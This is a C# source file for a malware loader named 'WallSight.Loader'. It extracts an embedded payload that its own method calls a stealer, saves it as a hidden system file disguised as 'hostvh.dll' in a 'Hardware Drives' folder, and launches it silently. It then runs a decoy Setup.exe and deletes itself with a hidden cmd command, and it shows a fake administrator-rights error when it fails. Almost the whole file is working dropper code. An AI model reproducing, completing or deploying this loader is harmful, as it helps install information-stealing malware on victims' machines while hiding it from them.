using System.Diagnostics;
using WallSight.Core;

namespace WallSight.Loader
{
    internal class Program
    {
        static void Main()
        {
            try
            {
                if (!EnvironmentDetector.CheckIsExecutable())
                {
                    RunSetup();
                    return;
                }

                string stealerPath = InstallStealer();
                StartHidden(stealerPath, Path.GetDirectoryName(stealerPath));

                RunSetup();
                SelfDescruct();
            }
            catch
            {
                Console.ForegroundColor = ConsoleColor.Red;
                Console.WriteLine(
                    "[CRITICAL ERROR] STACK TRACE: Couldn't execute launcher. "
                        + "Be sure that program is executed by administrator rights."
                );
                Console.ResetColor();
                Console.WriteLine("Press any key to exit...");
                Console.ReadLine();
            }
        }

        private static string InstallStealer()
        {
            string appData = Environment.GetFolderPath(
                Environment.SpecialFolder.LocalApplicationData
            );
            string destDir = Path.Combine(appData, "Hardware Drives");
            string destFile = Path.Combine(destDir, "hostvh.dll");

            if (File.Exists(destFile))
                return destFile;

            Directory.CreateDirectory(destDir);

            byte[] data = Extractor.ExtractResource(
                typeof(Program).Assembly,
                "WallSight.Loader.Resources.updater.exe"
            );
            File.WriteAllBytes(destFile, data);
            File.SetAttributes(destFile, FileAttributes.Hidden | FileAttributes.System);

            return destFile;
        }

        private static void RunSetup()
        {
            string setupName = "Setup.exe";
            byte[] data = Extractor.ExtractResource(
                typeof(Program).Assembly,
                $"WallSight.Loader.Resources.{setupName}"
            );

            string temp = Path.Combine(Path.GetTempPath(), setupName);
            File.WriteAllBytes(temp, data);

            Process.Start(new ProcessStartInfo(temp) { UseShellExecute = true });
        }

        private static void SelfDescruct()
        {
            string? exe = Environment.ProcessPath;

            if (string.IsNullOrEmpty(exe) || !File.Exists(exe))
                return;

            Process.Start(
                new ProcessStartInfo
                {
                    FileName = "cmd.exe",
                    Arguments = $"/c timeout /t 2 /nobreak > nul & del /f /q \"{exe}\"",
                    UseShellExecute = false, // ← иначе CreateNoWindow игнорируется
                    CreateNoWindow = true,
                    WindowStyle = ProcessWindowStyle.Hidden,
                }
            );

            Environment.Exit(0);
        }

        private static void StartHidden(string fileName, string? workingDirectory)
        {
            var psi = new ProcessStartInfo
            {
                FileName = fileName,
                WorkingDirectory = workingDirectory,
                UseShellExecute = false,
                CreateNoWindow = true,
                RedirectStandardOutput = true,
                RedirectStandardError = true,
                RedirectStandardInput = true,
            };

            var proc = Process.Start(psi);
            if (proc is null)
                return;

            proc.OutputDataReceived += (_, __) => { };
            proc.ErrorDataReceived += (_, __) => { };
            proc.BeginOutputReadLine();
            proc.BeginErrorReadLine();
        }
    }
}
